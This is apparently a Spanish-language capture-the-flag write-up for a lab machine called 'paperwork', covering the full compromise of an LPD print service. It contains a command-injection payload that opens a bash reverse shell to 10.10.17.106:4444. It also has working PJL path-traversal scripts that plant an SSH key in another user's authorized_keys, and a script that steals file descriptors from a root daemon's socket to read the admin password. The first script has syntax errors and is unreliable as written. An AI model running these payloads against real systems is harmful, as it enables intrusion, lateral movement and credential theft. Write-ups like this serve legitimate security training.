## Comenzamos a armar el script para conectarnos al servidor

### Identificación
el código que nos dieron nos da pistas acerca de como debemos entrar al servidor

```python
import socket
import select 

HOST = "10.129.248.117"
PORT = 1515
QUEUE "archive_intake"

mensaje malicioso = """'; bash -c 'bash -i >& /dev/tcp/10.10.17.106/4444 0>&1' ;'"""

def receive_available(sock, timeout=2):
    received = b""

    while True:
        readable,_,_ = select.select([sock],[],[],timeout)
        if not redeable:
            break

        chunk = sock.recv(1024)

        if not chunk:
            print ("[DEBUG] El servidor cerró la conexión ")
            break
        
        received += chunk
        print("[DEBUG] Recibido:", repr(chunk))
        print("[DEBUG] HEX:", chunk.hex())
    
    return received

# 2. Enviar un trabajo (Comando 2)
with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    print("# Inicializando impresión")

    s.connect((HOST, PORT))

    # 1. Solicitar acceso a la cola
    s.sendall(b"\x02" + QUEUE.encode() + b"\n")

    ack = s.recv(1)
    print("[DEBUG] ACK inicial:", repr(ack))

    if ack != b"\x00":
        print("Cola rechazada")
        exit()

    # 2. Construir contenido del trabajo
    payload = b"J" + mensaje_malicioso_bytes + b"\n"

    # 3. Enviar header del archivo
    header = f"\x02{len(payload)} cfA001localhost\n".encode()

    s.sendall(header)

    ack = s.recv(1)
    print("[DEBUG] ACK header:", repr(ack))

    if ack != b"\x00":
        print("Header rechazado")
        exit()

    # 4. Enviar contenido
    s.sendall(payload)

    # 5. Leer respuestas
    responses = receive_available(s, timeout=3)

    print("[DEBUG] Respuestas:", repr(responses))
    print("[DEBUG] HEX:", responses.hex())
```

Luego de comprobar que se acepta la conexión, el encabezado y la inyección de comandos procedo a lanzar la reverse shell.

```sh
# mi maquina
nc -nvlp 4444

# mi maquina | otra terminal
python3 script.py
```

### Tratamiento de la TTY

```sh
script /dev/null -c bash
ctrl + z
stty raw -echo; fg

reset xterm
```

### Resize de la terminal
```sh
# mi maquina
stty size

# maquina vulnerada
stty rows 54 columns 238
```

### Seteo de TERM

```sh
# permite ctrl + L
export TERM=xterm

```

## Intrusión

Entramos a la máquina y buscamos información del usuario

### Identidad y grupos
```sh
id
# uid=7(lp) gid=7(lp) groups=7(lp)
whomai
# lp
groups
# lp
```

### Información del sistema
```sh
hostname
# paperwork
uname -a
# Linux paperwork 6.17.0-40-generic #40-Ubuntu SMP PREEMPT_DYNAMIC Fri Jun 19 16:42:13 UTC 2026 x86_64 GNU/Linux
cat /etc/os-release
#PRETTY_NAME="Ubuntu 25.10"
#NAME="Ubuntu"
#VERSION_ID="25.10"
#VERSION="25.10 (Questing Quokka)"
#VERSION_CODENAME=questing
#ID=ubuntu
#ID_LIKE=debian
#HOME_URL="https://www.ubuntu.com/"
#SUPPORT_URL="https://help.ubuntu.com/"
#BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"
#PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"
#UBUNTU_CODENAME=questing
#LOGO=ubuntu-logo
```

### Usuarios del sistema
```sh
cat /etc/passwd
# muchos nologin
```

### Directorios y variables
```sh
pwd

env
#MEMORY_PRESSURE_WRITE=c29tZSAyMDAwMDAgMjAwMDAwMAA=
#PWD=/opt/LPDServer
#LOGNAME=lp
#SYSTEMD_EXEC_PID=986
#HOME=/var/spool/lpd
#LANG=en_US.UTF-8
#MEMORY_PRESSURE_WATCH=/sys/fs/cgroup/system.slice/lpdserver.service/memory.pressure
#INVOCATION_ID=d809123fa9584b6aaf1880e889c749e5
#LPD_QUEUE=archive_intake
#TERM=xterm
#USER=lp
#SHLVL=3
#JOURNAL_STREAM=9:11217
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
#_=/usr/bin/env

```


### Archivos del usuario

```sh
find / -user lp 2>/dev/null | grep -vE "proc"

#/dev/pts/0 -> nada
#/var/crash/_opt_LPDSERVER_server.py.7.crash -> archivo con info de un crash
#/tmp/archive.log -> 
```

A través del archivo de crash entendemos que algo pudo ejecutar el server.py, así que vamos a investigar

#### Búsqueda de servicios activos relacionados a paper/lpd


Listamos las unidades del tipo servicio que puedan contener "paper|lpd|print"
```sh
systemctl list-units --type=service | grep -iE 'lpd|paper|print'
# lpdserver.service
# paperwork.service
```
Ahora revisamos que hacen estos servicios
```sh
# lpdserver.service
systemctl cat lpdserver.service
# info de variables de entorno + donde se ejecuta
WorkingDirectory=/opt/LPDServer

# paperwork.service
systemctl cat paperwork.service
# info de donde se ejcuta
/usr/bin/paperwork-daemon # lo analizamos
```

### Analizando el paperwork-daemon

Se nombran muchas rutas 

```sh
# admin_fd = od.open(/etc/paperwork/admin_pins.conf,...)
# LOG_PATH = "/home/archivist/printer/logs/commands.log"
# socket_path = "/run/paperwork/mgmt.sock"
```

![diagrama del servicio paperwork-daemon](image.png)

### Movimiento lateral
enumeramos los puertos abiertos y vemos que archivist tiene un proceso corriendo en el puerto 9100, así que hacemos el movimiento lateral por ese proceso.

```sh
archivist  984  python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
```
intentamos conectarnos por un socket para ir consiguiendo información a través de python porque no tenemos netcat en la máquina.

```sh
python3 -c '
import socket
UEL = b"\x1b%-12345X"
payload = UEL + b"@PJL INFO ID\r\n@PJL INFO STATUS\r\n@PJL INFO FILESYS\r\n" + UEL
s = socket.socket(); s.settimeout(3)
s.connect(("127.0.0.1", 9100))
s.sendall(payload)
data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
except socket.timeout:
    pass
print(data.decode(errors="ignore"))
s.close()
'
# Nos responde 
# ❯ HP LASERJET 4ML
#  OK
#  VOLUME TOTAL SIZE FREE SPACE LOCATION LABEL STATUS
#  0:     1755136    1718272    <HT>     <HT>  READ-WRITE
```


Desde este volumen :0 comenzamos a ver si hay un path traversal 

#### Path Traversal
```sh
python3 -c '
import socket
UEL = b"\x1b%-12345X"
cmds = (b"@PJL FSDIRLIST NAME=\"0:/\" ENTRY=1 COUNT=30\r\n"
        b"@PJL FSDIRLIST NAME=\"0:/..\" ENTRY=1 COUNT=50\r\n")
s = socket.socket(); s.settimeout(3)
s.connect(("127.0.0.1", 9100))
s.sendall(UEL + cmds + UEL)
d = b""
try:
    while True:
        c = s.recv(4096)
        if not c: break
        d += c
except socket.timeout:
    pass
print(d.decode(errors="ignore"))
'
# Responde con los directorios y archivos dentro de /home/archivist
```

### Ssh

listamos el directorio ssh y vemos que solo tiene authorized_keys, asi que inyectamos nuestra key generada desde lp

#### Generarmos par de claves como LP
```sh
# como lp
ssh-keygen -t ed25519 -f /tmp/.a -N '' -q && cat /tmp/.a.pub
```

#### Inyectar clave en authorized keys
```sh
python3 -c '
import socket
pub = open("/tmp/.a.pub","rb").read()
if not pub.endswith(b"\n"): pub += b"\n"
UEL = b"\x1b%-12345X"
hdr = b"@PJL FSDOWNLOAD FORMAT:BINARY SIZE=%d NAME=\"0:/../.ssh/authorized_keys\"\r\n" % len(pub)
s = socket.socket(); s.settimeout(3)
s.connect(("127.0.0.1", 9100))
s.sendall(UEL + hdr + pub + UEL)
try:
    while True:
        if not s.recv(4096): break
except socket.timeout:
    pass
s.close()
print("Escrito:", len(pub), "bytes")
'
```
Pero al revisar si podemos ingresar vemos que no cargamos nada, revisamos como es la sintaxis y vemos que es primero name y luego size

```sh
python3 -c '
import socket, time
pub = open("/tmp/.a.pub","rb").read()
if not pub.endswith(b"\n"): pub += b"\n"
UEL = b"\x1b%-12345X"
hdr = b"@PJL FSDOWNLOAD NAME=\"0:/../.ssh/authorized_keys\" SIZE=%d\r\n" % len(pub)
s = socket.socket(); s.settimeout(3)
s.connect(("127.0.0.1", 9100))
s.sendall(UEL + hdr + pub)
time.sleep(0.4)
try:
    print(s.recv(4096).decode(errors="ignore"))
except socket.timeout:
    pass
s.close()

```

#### Nos movemos al usuario archivist
```sh
ssh -i /tmp/.a -o StrictHostKeyChecking=no -o PasswordAuthentication=no archivist@127.0.0.1 id
# nos arroja el id como archivist
```

### Escalada de privilegios
Hacemos la escalada uniendo las piezas.

```sh
# forzamos la ejecución de trigger_lockdown
echo "FSQUERY trigger" >> /home/archivist/printer/logs/commands.log

# creamos el script de python
cat > /tmp/pwn.py <<'EOF'
import socket, array, os
SOCK = "/run/paperwork/mgmt.sock"
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)
isz = array.array("i").itemsize
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_SPACE(2 * isz))
print("MSG:", msg.decode(errors="ignore"))
fds = array.array("i")
for level, typ, cmsg in ancdata:
    if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
        fds.frombytes(cmsg[: len(cmsg) - (len(cmsg) % isz)])
print("FDs recibidos:", list(fds))
for fd in fds:
    try:
        data = os.pread(fd, 4096, 0)
        print(f"--- fd {fd} ---")
        print(data.decode(errors="ignore"))
    except Exception as e:
        print(f"fd {fd}: {e}")
s.close()
EOF

# ejecutamos con python
python3 /tmp/pwn.py

# leyendo los descriptores de archivo obtenemos la password de admin (root)
```



